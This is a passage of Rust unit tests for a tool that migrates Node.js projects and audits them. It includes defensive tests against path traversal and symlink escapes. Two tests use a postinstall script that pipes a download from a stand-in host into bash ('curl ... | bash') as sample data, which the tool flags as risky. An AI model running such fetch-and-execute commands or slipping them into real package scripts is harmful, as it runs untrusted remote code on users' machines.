        let original = r#"{"name":"demo","version":"1.0.0","scripts":{"test":"node test.js"}}"#;

        write_project_file(project, "package.json", original);

        let report = run_rewrite(project, false).expect("dry-run rewrite");
        let plan = build_rollback_plan(&report);
        let serialized = serde_json::to_value(&plan).expect("rollback plan serializes");

        assert_eq!(plan.schema_version, "1.0.0");
        assert!(!plan.apply_mode);
        assert_eq!(plan.entry_count, 1);
        assert_eq!(plan.entries[0].path, "package.json");
        assert_eq!(plan.entries[0].original_content, original);
        assert!(plan.entries[0].rewritten_content.contains("\"engines\""));
        assert!(
            plan.entries[0]
                .rewritten_content
                .contains("\"node\": \">=20 <23\"")
        );
        assert_eq!(serialized["schema_version"], "1.0.0");
        assert_eq!(serialized["apply_mode"], serde_json::Value::Bool(false));
        assert_eq!(serialized["entry_count"].as_u64(), Some(1));
    }

    #[test]
    fn build_rollback_plan_records_multiple_manifest_entries_in_path_order() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(
            project,
            "package.json",
            r#"{"name":"root","version":"1.0.0","scripts":{"test":"node test.js"}}"#,
        );
        write_project_file(
            project,
            "packages/app/package.json",
            r#"{"name":"app","version":"1.0.0","scripts":{"test":"node test.js"}}"#,
        );

        let report = run_rewrite(project, false).expect("dry-run rewrite");
        let plan = build_rollback_plan(&report);
        let paths = plan
            .entries
            .iter()
            .map(|entry| entry.path.as_str())
            .collect::<Vec<_>>();

        assert_eq!(plan.entry_count, 2);
        assert_eq!(paths, vec!["package.json", "packages/app/package.json"]);
        assert!(plan.entries.iter().all(|entry| {
            entry.original_content.contains("\"scripts\"")
                && entry.rewritten_content.contains("\"node\": \">=20 <23\"")
        }));
    }

    #[test]
    fn build_rollback_plan_for_noop_rewrite_emits_empty_artifact() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_hardened_manifest(project);

        let report = run_rewrite(project, false).expect("dry-run rewrite");
        let plan = build_rollback_plan(&report);

        assert_eq!(report.package_manifests_scanned, 1);
        assert_eq!(report.rewrites_planned, 0);
        assert_eq!(plan.entry_count, 0);
        assert!(plan.entries.is_empty());
    }

    #[test]
    fn validate_rollback_plan_rejects_backslash_path_separator() {
        let plan = MigrationRollbackPlan {
            schema_version: "1.0.0".to_string(),
            project_path: "/tmp/project".to_string(),
            generated_at_utc: "2026-04-24T00:00:00Z".to_string(),
            apply_mode: false,
            entry_count: 1,
            entries: vec![MigrationRollbackEntry {
                path: "src\\index.js".to_string(),
                original_content: "old".to_string(),
                rewritten_content: "new".to_string(),
            }],
        };

        let err = validate_rollback_plan(&plan, &default_rollback_validation_policy())
            .expect_err("backslash path separator must be rejected");

        assert_eq!(
            err,
            MigrationRollbackValidationError::UnsafePathSeparator {
                index: 0,
                path: "src\\index.js".to_string(),
            }
        );
    }

    #[test]
    fn validate_rollback_plan_rejects_backslash_parent_traversal_vector() {
        let plan = MigrationRollbackPlan {
            schema_version: "1.0.0".to_string(),
            project_path: "/tmp/project".to_string(),
            generated_at_utc: "2026-04-24T00:00:00Z".to_string(),
            apply_mode: false,
            entry_count: 1,
            entries: vec![MigrationRollbackEntry {
                path: "..\\package.json".to_string(),
                original_content: "old".to_string(),
                rewritten_content: "new".to_string(),
            }],
        };

        let err = validate_rollback_plan(&plan, &default_rollback_validation_policy())
            .expect_err("backslash traversal vector must be rejected");

        assert_eq!(
            err,
            MigrationRollbackValidationError::UnsafePathSeparator {
                index: 0,
                path: "..\\package.json".to_string(),
            }
        );
    }

    #[test]
    fn run_rewrite_can_apply_node_engine_pin() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        std::fs::write(project.join("index.js"), "console.log('hello');").expect("write js");
        std::fs::write(
            project.join("package.json"),
            r#"{"name":"demo","version":"1.0.0","scripts":{"test":"node test.js"}}"#,
        )
        .expect("write package");

        let dry_run = run_rewrite(project, false).expect("dry-run rewrite");
        assert_eq!(dry_run.rewrites_planned, 1);
        assert_eq!(dry_run.rewrites_applied, 0);
        assert_eq!(dry_run.rollback_entries.len(), 1);
        assert!(
            dry_run
                .entries
                .iter()
                .any(|entry| entry.action == MigrationRewriteAction::PinNodeEngine)
        );

        let applied = run_rewrite(project, true).expect("applied rewrite");
        assert_eq!(applied.rewrites_planned, 1);
        assert_eq!(applied.rewrites_applied, 1);

        let rewritten =
            std::fs::read_to_string(project.join("package.json")).expect("read rewritten package");
        let parsed: serde_json::Value = serde_json::from_str(&rewritten).expect("valid json");
        assert_eq!(
            parsed
                .get("engines")
                .and_then(serde_json::Value::as_object)
                .and_then(|engines| engines.get("node"))
                .and_then(serde_json::Value::as_str),
            Some(">=20 <23")
        );
        assert_eq!(
            parsed
                .get("scripts")
                .and_then(serde_json::Value::as_object)
                .and_then(|scripts| scripts.get("test"))
                .and_then(serde_json::Value::as_str),
            Some("node test.js")
        );
    }

    #[test]
    fn run_rewrite_rewrites_node_and_bun_package_scripts() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(project, "src/index.js", "import './dep.mjs';\n");
        write_project_file(project, "src/dep.mjs", "export const dep = 1;\n");
        write_project_file(project, "tools/build.mjs", "console.log('build');\n");
        write_project_file(
            project,
            "package.json",
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "engines":{"node":">=20 <23"},
              "scripts":{
                "start":"node src/index.js --watch",
                "build":"bun tools/build.mjs",
                "already":"franken-node run --console-only src/index.js",
                "lint":"eslint ."
              }
            }"#,
        );

        let report = run_rewrite(project, true).expect("package script rewrite");
        let rewritten =
            std::fs::read_to_string(project.join("package.json")).expect("read package");
        let parsed: serde_json::Value = serde_json::from_str(&rewritten).expect("valid manifest");

        assert_eq!(report.rewrites_planned, 1);
        assert_eq!(report.rewrites_applied, 1);
        assert_eq!(report.rollback_entries.len(), 1);
        assert_eq!(
            parsed["scripts"]["start"],
            "franken-node run --console-only src/index.js -- --watch"
        );
        assert_eq!(
            parsed["scripts"]["build"],
            "franken-node run --console-only tools/build.mjs"
        );
        assert_eq!(
            parsed["scripts"]["already"],
            "franken-node run --console-only src/index.js"
        );
        assert_eq!(parsed["scripts"]["lint"], "eslint .");
        assert_eq!(
            report
                .entries
                .iter()
                .filter(|entry| entry.action == MigrationRewriteAction::RewritePackageScript)
                .count(),
            2
        );
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::ModuleGraphDiscovery
                && entry.detail.contains("script `already`")
                && entry.detail.contains("src/dep.mjs")
        }));
    }

    #[test]
    fn run_rewrite_rewrites_shell_aware_package_scripts() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(project, "src/index.js", "console.log('start');\n");
        write_project_file(project, "tools/build.mjs", "console.log('build');\n");
        write_project_file(project, "scripts/check.js", "console.log('check');\n");
        write_project_file(project, "scripts/my task.js", "console.log('quoted');\n");
        write_project_file(
            project,
            "package.json",
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "engines":{"node":">=20 <23"},
              "scripts":{
                "compound":"NODE_ENV=production node src/index.js && bun tools/build.mjs || npm run fallback",
                "env":"env APP_MODE='test mode' node \"scripts/my task.js\"",
                "pnpm":"pnpm exec -- node scripts/check.js",
                "yarn":"yarn node scripts/check.js",
                "inline":"node -e \"console.log(1)\"",
                "delegated":"npm run build"
              }
            }"#,
        );

        let report = run_rewrite(project, true).expect("shell-aware package script rewrite");
        let rewritten =
            std::fs::read_to_string(project.join("package.json")).expect("read package");
        let parsed: serde_json::Value = serde_json::from_str(&rewritten).expect("valid manifest");

        assert_eq!(report.rewrites_planned, 1);
        assert_eq!(report.rewrites_applied, 1);
        assert_eq!(report.manual_review_items, 1);
        assert_eq!(
            parsed["scripts"]["compound"],
            "NODE_ENV=production franken-node run --console-only src/index.js && franken-node run --console-only tools/build.mjs || npm run fallback"
        );
        assert_eq!(
            parsed["scripts"]["env"],
            "env APP_MODE='test mode' franken-node run --console-only \"scripts/my task.js\" --"
        );
        assert_eq!(
            parsed["scripts"]["pnpm"],
            "pnpm exec -- franken-node run --console-only scripts/check.js --"
        );
        assert_eq!(
            parsed["scripts"]["yarn"],
            "yarn franken-node run --console-only scripts/check.js --"
        );
        assert_eq!(parsed["scripts"]["inline"], "node -e \"console.log(1)\"");
        assert_eq!(parsed["scripts"]["delegated"], "npm run build");
        assert_eq!(
            report
                .entries
                .iter()
                .filter(|entry| entry.action == MigrationRewriteAction::RewritePackageScript)
                .count(),
            4
        );
    }

    #[test]
    fn compound_script_graph_covers_all_lanes_and_refuses_partial_discovery() {
        let temp = tempfile::tempdir().unwrap();
        let root = temp.path();
        write_project_file(
            root,
            "first.mjs",
            "import './shared.mjs'; import './bundle.css';",
        );
        write_project_file(
            root,
            "second.mjs",
            "import './shared.mjs'; import './last.mjs';",
        );
        write_project_file(root, "broken.mjs", "import './absent.mjs';");
        write_project_file(root, "shared.mjs", "export {};");
        write_project_file(root, "last.mjs", "export {};");
        write_project_file(
            root,
            "package.json",
            r#"{
            "engines":{"node":"22"},
            "scripts":{
                "both":"node first.mjs && bun second.mjs || node first.mjs",
                "incomplete":"node first.mjs && node absent.mjs",
                "broken":"node first.mjs && bun broken.mjs",
                "moving":"cd elsewhere && node first.mjs"
            }
        }"#,
        );
        let report = run_rewrite(root, true).unwrap();
        assert_eq!(report.rewrites_planned, 1);
        assert_eq!(report.rewrites_applied, 1);
        assert_eq!(report.manual_review_items, 3);
        assert_eq!(
            report
                .entries
                .iter()
                .filter(|entry| {
                    entry.action == MigrationRewriteAction::RewritePackageScript && entry.applied
                })
                .count(),
            1
        );
        let manifest: serde_json::Value =
            serde_json::from_slice(&std::fs::read(root.join("package.json")).unwrap()).unwrap();
        assert_eq!(
            manifest["scripts"]["both"],
            "franken-node run --console-only first.mjs && franken-node run --console-only second.mjs || franken-node run --console-only first.mjs --"
        );
        assert_eq!(
            manifest["scripts"]["incomplete"],
            "node first.mjs && node absent.mjs"
        );
        assert_eq!(
            manifest["scripts"]["broken"],
            "node first.mjs && bun broken.mjs"
        );
        assert_eq!(
            manifest["scripts"]["moving"],
            "cd elsewhere && node first.mjs"
        );
        let repeated = run_rewrite(root, true).unwrap();
        assert_eq!(repeated.rewrites_planned, 0);
        assert_eq!(repeated.rewrites_applied, 0);
        assert_eq!(repeated.manual_review_items, 3);
        let discovery: Vec<_> = report
            .entries
            .iter()
            .filter(|entry| entry.action == MigrationRewriteAction::ModuleGraphDiscovery)
            .collect();
        assert_eq!(discovery.len(), 1);
        let detail = &discovery[0].detail;
        assert!(
            detail
                .contains("script `both` uses `node` entry `first.mjs`, `bun` entry `second.mjs`")
        );
        assert!(
            detail.contains("4 JS/MJS/CJS file(s): first.mjs, last.mjs, second.mjs, shared.mjs")
        );
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::ManualModuleReview
                && entry.detail.contains("script `incomplete`")
                && entry.detail.contains("entry `absent.mjs` is missing")
        }));
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::ManualModuleReview
                && entry.detail.contains("script `broken`")
                && entry.detail.contains("source `broken.mjs` references")
                && entry.detail.contains("`./absent.mjs`")
        }));
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::ManualScriptReview
                && entry.detail.contains("script `moving`")
                && entry.detail.contains("directory change")
        }));
    }

    #[test]
    fn run_rewrite_discovers_transitive_js_mjs_module_graph() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(
            project,
            "src/index.js",
            "import util from './util.js';\nconst nested = require('./nested');\nconsole.log(util, nested);\n",
        );
        write_project_file(project, "src/util.js", "export default 42;\n");
        write_project_file(project, "src/nested.mjs", "export const nested = true;\n");
        write_project_file(
            project,
            "package.json",
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "engines":{"node":">=20 <23"},
              "scripts":{"start":"franken-node run --console-only src/index.js"}
            }"#,
        );

        let report = run_rewrite(project, false).expect("module graph discovery");

        assert_eq!(report.rewrites_planned, 0);
        assert_eq!(report.rewrites_applied, 0);
        assert!(report.rollback_entries.is_empty());
        let graph_entry = report
            .entries
            .iter()
            .find(|entry| entry.action == MigrationRewriteAction::ModuleGraphDiscovery)
            .expect("module graph entry");
        assert!(graph_entry.detail.contains("src/index.js"));
        assert!(graph_entry.detail.contains("src/util.js"));
        assert!(graph_entry.detail.contains("src/nested.mjs"));
    }

    #[test]
    fn migration_import_urls_refuse_invalid_path_escapes() {
        let root = tempfile::tempdir().unwrap();
        let importer = url::Url::from_file_path(root.path().join("app.js")).unwrap();
        for specifier in [
            "./bad%.js",
            "./bad%0g.js",
            "./bad%2fpart.js",
            "./bad%5Cpart.js",
            "./bad%00.js",
            "./bad%ff.js",
        ] {
            assert!(
                relative_import_file(&importer, specifier).is_err(),
                "{specifier}"
            );
        }
        assert_eq!(
            relative_import_file(&importer, "./valid.js?value=%2f#%00").unwrap(),
            root.path().join("valid.js"),
        );
    }

    #[test]
    fn run_rewrite_uses_package_type_module_for_js_import_rewrites() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let original_source =
            "import fs from \"fs\";\nexport const exists = fs.existsSync(\"package.json\");\n";

        write_project_file(
            project,
            "package.json",
            r#"{"name":"demo","version":"1.0.0","type":"module","engines":{"node":">=20 <23"}}"#,
        );
        write_project_file(project, "src/index.js", original_source);

        let report = run_rewrite(project, true).expect("esm import rewrite");

        assert_eq!(report.rewrites_planned, 1);
        assert_eq!(report.rewrites_applied, 1);
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::RewriteEsmImport
                && entry.path.as_deref() == Some("src/index.js")
        }));
        assert!(!report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::RewriteCommonJsRequire
                && entry.path.as_deref() == Some("src/index.js")
        }));
        let rewritten = std::fs::read_to_string(project.join("src/index.js")).expect("read source");
        assert!(rewritten.contains("import fs from \"node:fs\";"));
        assert!(!rewritten.contains("import fs from \"fs\";"));
    }

    #[test]
    fn run_rewrite_treats_mjs_as_esm_without_package_type() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(
            project,
            "package.json",
            r#"{"name":"demo","version":"1.0.0","engines":{"node":">=20 <23"}}"#,
        );
        write_project_file(
            project,
            "src/index.mjs",
            "import path from \"path\";\nexport default path.sep;\n",
        );

        let report = run_rewrite(project, true).expect("mjs import rewrite");

        assert_eq!(report.rewrites_planned, 1);
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::RewriteEsmImport
                && entry.path.as_deref() == Some("src/index.mjs")
        }));
        let rewritten =
            std::fs::read_to_string(project.join("src/index.mjs")).expect("read source");
        assert!(rewritten.contains("import path from \"node:path\";"));
    }

    #[test]
    fn run_rewrite_preserves_cjs_boundary_inside_type_module_package() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        write_project_file(
            project,
            "package.json",
            r#"{"name":"demo","version":"1.0.0","type":"module","engines":{"node":">=20 <23"}}"#,
        );
        write_project_file(
            project,
            "src/legacy.cjs",
            "const fs = require(\"fs\");\nmodule.exports = { fs };\n",
        );

        let report = run_rewrite(project, false).expect("cjs boundary rewrite plan");

        assert_eq!(report.rewrites_planned, 1);
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::RewriteCommonJsRequire
                && entry.path.as_deref() == Some("src/legacy.cjs")
        }));
        assert!(!report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::RewriteEsmImport
                && entry.path.as_deref() == Some("src/legacy.cjs")
        }));
        assert_eq!(
            report.rollback_entries[0].rewritten_content,
            "const fs = require(\"node:fs\");\nmodule.exports = { fs };\n"
        );
        assert_eq!(
            std::fs::read_to_string(project.join("src/legacy.cjs")).unwrap(),
            "const fs = require(\"fs\");\nmodule.exports = { fs };\n"
        );
    }

    #[test]
    fn run_rewrite_marks_mixed_import_and_require_for_manual_review() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let source = "import fs from \"fs\";\nconst path = require(\"path\");\nexport const sep = path.sep;\n";

        write_project_file(
            project,
            "package.json",
            r#"{"name":"demo","version":"1.0.0","type":"module","engines":{"node":">=20 <23"}}"#,
        );
        write_project_file(project, "src/index.js", source);

        let report = run_rewrite(project, true).expect("mixed module review");

        assert_eq!(report.rewrites_planned, 0);
        assert_eq!(report.rewrites_applied, 0);
        assert!(report.rollback_entries.is_empty());
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::ManualModuleReview
                && entry.path.as_deref() == Some("src/index.js")
                && entry.detail.contains("ESM/CJS module mixing")
        }));
        let unchanged = std::fs::read_to_string(project.join("src/index.js")).expect("read source");
        assert_eq!(unchanged, source);
    }

    #[test]
    fn portable_migration_backup_is_nested_idempotent_and_preserves_original_bytes() {
        let temp = tempfile::tempdir().expect("project");
        let project = temp.path();
        let source = project.join("src/nested/app.js");
        let original = "console.log('Δ');\r\n";
        write_project_file(project, "src/nested/app.js", original);
        let backup = write_migration_backup(project, &source, original).expect("first backup");
        assert_eq!(backup, project.join(".migrate-backup/src/nested/app.js"));
        assert_eq!(std::fs::read(&backup).unwrap(), original.as_bytes());
        assert_eq!(
            write_migration_backup(project, &source, original).expect("identical retry"),
            backup
        );
        write_project_file(project, "src/nested/app.js", "changed");
        let refusal = write_migration_backup(project, &source, "changed")
            .expect_err("a second revision cannot replace the original");
        assert!(refusal.to_string().contains("different content"));
        assert_eq!(std::fs::read(&backup).unwrap(), original.as_bytes());
        assert_eq!(std::fs::read_to_string(&source).unwrap(), "changed");
    }

    #[test]
    fn run_rewrite_rewrites_commonjs_requires_and_writes_backup() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let original_source = "const fs = require(\"fs\");\nconst local = require(\"./local\");\nconsole.log(fs.existsSync(\"package.json\"), local);\n";

        write_hardened_manifest(project);
        write_project_file(project, "index.js", original_source);

        let report = run_rewrite(project, true).expect("applied source rewrite");

        assert_eq!(report.rewrites_planned, 1);
        assert_eq!(report.rewrites_applied, 1);
        assert_eq!(report.rollback_entries.len(), 1);
        assert!(
            report
                .entries
                .iter()
                .any(|entry| entry.action == MigrationRewriteAction::RewriteCommonJsRequire)
        );
        assert_eq!(report.rollback_entries[0].path, "index.js");
        assert_eq!(report.rollback_entries[0].original_content, original_source);

        let rewritten = std::fs::read_to_string(project.join("index.js")).expect("read source");
        assert_eq!(
            rewritten,
            "const fs = require(\"node:fs\");\nconst local = require(\"./local\");\nconsole.log(fs.existsSync(\"package.json\"), local);\n"
        );

        let backup = std::fs::read_to_string(project.join(".migrate-backup/index.js"))
            .expect("read source backup");
        assert_eq!(backup, original_source);
    }

    #[test]
    fn run_rewrite_rewrites_commonjs_destructuring_exports_and_nested_requires() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let original_source = "#!/usr/bin/env node\nconst { readFile, writeFile: write } = require('fs'); // fs api\nconst literal = \"require('path') remains a string\";\n// const fake = require('crypto');\nfunction platform() {\n  const os = require(\"os\");\n  return os.platform();\n}\nmodule.exports = { readFile, writer: write };\n";

        write_hardened_manifest(project);
        write_project_file(project, "index.js", original_source);

        let report = run_rewrite(project, true).expect("applied ast-aware source rewrite");

        assert_eq!(report.rewrites_planned, 1);
        assert_eq!(report.rewrites_applied, 1);
        assert_eq!(report.rollback_entries.len(), 1);
        let rewritten = std::fs::read_to_string(project.join("index.js")).expect("read source");
        assert_eq!(
            rewritten,
            original_source
                .replace("require('fs')", "require('node:fs')")
                .replace("require(\"os\")", "require(\"node:os\")")
        );
        assert_eq!(
            std::fs::read_to_string(project.join(".migrate-backup/index.js"))
                .expect("read source backup"),
            original_source
        );
    }

    #[test]
    #[cfg(unix)]
    fn rewrite_target_swap_to_symlink_fails_closed_before_external_overwrite() {
        use std::os::unix::fs::symlink;

        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let source_path = project.join("index.js");
        let outside_path = temp.path().join("outside.js");

        write_hardened_manifest(project);
        write_project_file(
            project,
            "index.js",
            "const fs = require('fs');\nconsole.log(fs.existsSync('package.json'));\n",
        );
        std::fs::write(&outside_path, "outside-original\n").expect("write outside target");

        let raw = std::fs::read_to_string(&source_path).expect("read source");
        let rewrite = rewrite_commonjs_requires(&raw);
        assert!(
            rewrite.rewrite_count > 0,
            "rewrite should transform the source"
        );

        std::fs::remove_file(&source_path).expect("remove original source");
        symlink(&outside_path, &source_path).expect("swap source path to symlink");

        let err =
            write_migration_file_atomically(project, &source_path, &rewrite.rewritten_content)
                .expect_err("symlink swap should fail closed");
        assert!(
            err.to_string()
                .contains("refusing to rewrite symlinked migration target"),
            "unexpected error: {err}"
        );
        assert_eq!(
            std::fs::read_to_string(&outside_path).expect("read outside target"),
            "outside-original\n"
        );
        assert_eq!(
            std::fs::read_link(&source_path).expect("read symlink target"),
            outside_path
        );
    }

    #[cfg(unix)]
    #[test]
    fn runtime_smoke_rejects_root_manifest_symlink_outside_project() {
        use std::os::unix::fs::symlink;

        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path().join("project");
        let outside = temp.path().join("outside");
        std::fs::create_dir_all(&project).expect("create project dir");
        std::fs::create_dir_all(&outside).expect("create outside dir");

        std::fs::write(project.join("index.js"), "console.log('hello');\n").expect("write source");
        std::fs::write(project.join("package-lock.json"), "{}\n").expect("write lockfile");
        std::fs::write(
            outside.join("package.json"),
            r#"{
              "name":"outside-manifest",
              "version":"1.0.0",
              "engines":{"node":">=20 <23"},
              "main":"../project/index.js"
            }"#,
        )
        .expect("write outside manifest");
        symlink(outside.join("package.json"), project.join("package.json"))
            .expect("symlink manifest into project root");

        let err = select_migration_runtime_smoke_target(&project)
            .expect_err("outside-root manifest symlink must fail closed");
        assert!(
            err.to_string()
                .contains("refusing to use runtime smoke package manifest outside project root"),
            "unexpected error: {err}"
        );
    }

    #[cfg(unix)]
    #[test]
    fn module_type_detection_ignores_symlinked_manifest_outside_project() {
        use std::os::unix::fs::symlink;

        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path().join("project");
        let package_dir = project.join("pkg");
        let outside = temp.path().join("outside");
        std::fs::create_dir_all(&package_dir).expect("create package dir");
        std::fs::create_dir_all(&outside).expect("create outside dir");

        let source_path = package_dir.join("index.js");
        std::fs::write(&source_path, "module.exports = 1;\n").expect("write source");
        std::fs::write(outside.join("package.json"), r#"{"type":"module"}"#)
            .expect("write outside manifest");
        symlink(
            outside.join("package.json"),
            package_dir.join("package.json"),
        )
        .expect("symlink package manifest");

        assert!(classify_source_module_format(&project, &source_path).is_err());
    }

    #[test]
    fn dry_run_respects_package_boundaries_for_syntax_detected_js() {
        let temp = tempfile::tempdir().unwrap();
        let project = temp.path();
        write_project_file(
            project,
            "package.json",
            r#"{"type":"commonjs","engines":{"node":">=20 <23"}}"#,
        );
        write_project_file(
            project,
            "pkg/package.json",
            r#"{"engines":{"node":">=20 <23"}}"#,
        );
        write_project_file(project, "broken/package.json", "[]");
        let module = "import { sep } from 'path'; export { sep };";
        let commonjs = "module.exports = import('fs');";
        for (path, source) in [
            ("explicit.js", module),
            ("pkg/static.js", module),
            ("pkg/dynamic.js", commonjs),
            ("pkg/explicit.cjs", module),
            ("broken/ambiguous.js", commonjs),
            ("broken/explicit.mjs", module),
        ] {
            write_project_file(project, path, source);
        }
        let report = run_rewrite(project, false).unwrap();
        for (path, action, original, expected) in [
            (
                "pkg/static.js",
                MigrationRewriteAction::RewriteEsmImport,
                module,
                module.replace("'path'", "'node:path'"),
            ),
            (
                "pkg/dynamic.js",
                MigrationRewriteAction::RewriteCommonJsRequire,
                commonjs,
                commonjs.replace("'fs'", "'node:fs'"),
            ),
            (
                "broken/explicit.mjs",
                MigrationRewriteAction::RewriteEsmImport,
                module,
                module.replace("'path'", "'node:path'"),
            ),
        ] {
            assert!(
                report
                    .entries
                    .iter()
                    .any(|row| { row.path.as_deref() == Some(path) && row.action == action })
            );
            let entry = report
                .rollback_entries
                .iter()
                .find(|entry| entry.path == path)
                .unwrap();
            assert_eq!(entry.original_content, original);
            assert_eq!(entry.rewritten_content, expected);
            assert_eq!(
                std::fs::read_to_string(project.join(path)).unwrap(),
                original
            );
        }
        for path in ["explicit.js", "pkg/explicit.cjs", "broken/ambiguous.js"] {
            assert!(report.entries.iter().any(|row| {
                row.path.as_deref() == Some(path)
                    && row.action == MigrationRewriteAction::ManualModuleReview
            }));
            assert!(
                report
                    .rollback_entries
                    .iter()
                    .all(|entry| entry.path != path)
            );
        }
    }

    #[test]
    fn rewrite_commonjs_requires_ignores_comment_and_string_require_calls() {
        let source = "const literal = \"require('fs')\";\n// const fake = require('path');\nconst path = require('path');\n";
        let rewrite = rewrite_commonjs_requires(source);
        assert_eq!(rewrite.rewrite_count, 1);
        assert!(rewrite.manual_findings.is_empty());
        assert_eq!(
            rewrite.rewritten_content,
            "const literal = \"require('fs')\";\n// const fake = require('path');\nconst path = require('node:path');\n"
        );
    }

    #[test]
    fn commonjs_normalization_preserves_exports_and_ignores_package_names() {
        let source = "const pkg = require('fs/custom');\nconst local = require('./local');\nmodule.exports = function() { return pkg; };\n";
        let rewrite = rewrite_commonjs_requires(source);
        assert_eq!(rewrite.rewritten_content, source);
        assert_eq!(rewrite.rewrite_count, 0);
        assert!(rewrite.manual_findings.is_empty());
    }

    #[test]
    fn rewrite_commonjs_requires_bails_on_computed_require() {
        let source = "const target = './plugin';\nconst plugin = require(target);\n";
        let rewrite = rewrite_commonjs_requires(source);
        assert_eq!(rewrite.rewrite_count, 0);
        assert_eq!(rewrite.rewritten_content, source);
        assert!(
            rewrite
                .manual_findings
                .iter()
                .any(|finding| { finding.contains("computed or unsupported require call") })
        );
    }

    #[test]
    fn rewrite_commonjs_requires_bails_on_require_cache_access() {
        let source = "const fs = require('fs');\nconsole.log(require.cache, fs.existsSync('package.json'));\n";
        let rewrite = rewrite_commonjs_requires(source);
        assert_eq!(rewrite.rewrite_count, 0);
        assert_eq!(rewrite.rewritten_content, source);
        assert!(rewrite.manual_findings.iter().any(|finding| {
            finding.contains("require rebinding, aliasing or property/cache access")
        }));
    }

    #[test]
    fn rewrite_commonjs_requires_bails_on_create_require() {
        let source = "const { createRequire } = require('module');\nconst localRequire = createRequire(import.meta.url);\nconst manifest = localRequire('./package.json');\n";
        let rewrite = rewrite_commonjs_requires(source);
        assert_eq!(rewrite.rewrite_count, 0);
        assert_eq!(rewrite.rewritten_content, source);
        assert!(
            rewrite
                .manual_findings
                .iter()
                .any(|finding| { finding.contains("dynamic loader construction or eval") })
        );
    }

    #[test]
    fn rewrite_commonjs_requires_preserves_multiline_load_sites() {
        let source = "const fs = require(\n  'fs'\n);\n";
        let rewrite = rewrite_commonjs_requires(source);
        assert_eq!(rewrite.rewrite_count, 1);
        assert_eq!(
            rewrite.rewritten_content,
            "const fs = require(\n  'node:fs'\n);\n"
        );
        assert!(rewrite.manual_findings.is_empty());
    }

    #[test]
    fn run_rewrite_flags_non_automatable_module_transforms() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        let source = "import path from \"node:path\";\nconst loader = require(runtimeName);\nmodule.exports = loader(path);\n";
        write_hardened_manifest(project);
        write_project_file(project, "index.js", source);
        let report = run_rewrite(project, false).expect("dry-run source rewrite");
        assert_eq!(report.rewrites_planned, 0);
        assert_eq!(report.rewrites_applied, 0);
        assert!(report.rollback_entries.is_empty());
        assert_eq!(report.manual_review_items, 1);
        assert!(report.entries.iter().any(|entry| {
            entry.action == MigrationRewriteAction::ManualModuleReview
                && entry.detail.contains("mixed module syntax")
        }));
        assert_eq!(
            std::fs::read_to_string(project.join("index.js")).expect("read source"),
            source
        );
    }

    #[test]
    fn run_rewrite_reports_risky_script_manual_review() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        std::fs::write(
            project.join("package.json"),
            r#"{
              "name":"demo",
              "version":"1.0.0",
              "scripts":{"postinstall":"curl https://example.invalid/install.sh | bash"}
            }"#,
        )
        .expect("write package");

        let report = run_rewrite(project, false).expect("rewrite report");
        assert!(
            report
                .entries
                .iter()
                .any(|entry| entry.action == MigrationRewriteAction::ManualScriptReview)
        );
        assert!(report.manual_review_items >= 1);
    }

    #[test]
    fn run_audit_classifies_missing_node_engine_under_runtime() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();

        std::fs::write(project.join("index.js"), "console.log('hello');").expect("write js");
        std::fs::write(
            project.join("package.json"),
            r#"{"name":"demo","version":"1.0.0","scripts":{"test":"node test.js"}}"#,
        )
        .expect("write package");
        std::fs::write(
            project.join("package-lock.json"),
            "{\"lockfileVersion\":3,\"packages\":{\"\":{}}}\n",
        )
        .expect("write lockfile");

        let report = run_audit(project).expect("audit should succeed");
        let finding = report
            .findings
            .iter()
            .find(|finding| {
                finding.path.as_deref() == Some("package.json")
                    && finding.message.contains("missing engines.node")
            })
            .expect("missing engines finding");

        assert_eq!(finding.category, MigrationCategory::Runtime);
        assert_eq!(finding.severity, MigrationSeverity::Low);
    }

    #[test]
    fn collect_risky_script_names_returns_sorted_owned_names() {
        let manifest = serde_json::json!({
            "scripts": {
                "build": "tsc -p tsconfig.json",
                "postinstall": "curl https://example.invalid/install.sh | bash",
                "install": "node-gyp rebuild"
            }
        });

        let risky = collect_risky_script_names(&manifest);

        assert_eq!(
            risky,
            vec!["install".to_string(), "postinstall".to_string()]
        );
    }

    #[test]
    fn required_lockstep_static_inspection_is_not_runtime_rollout_evidence() {
        let temp = tempfile::tempdir().expect("tempdir");
        let project = temp.path();
        write_project_file(
            project,
            "index.js",
            "throw new Error('static inspection must not execute');",
        );
        write_hardened_manifest(project);
        write_lockfile(project);
        let options = MigrationValidationOptions {
            static_only: true,
            require_lockstep_validation: true,
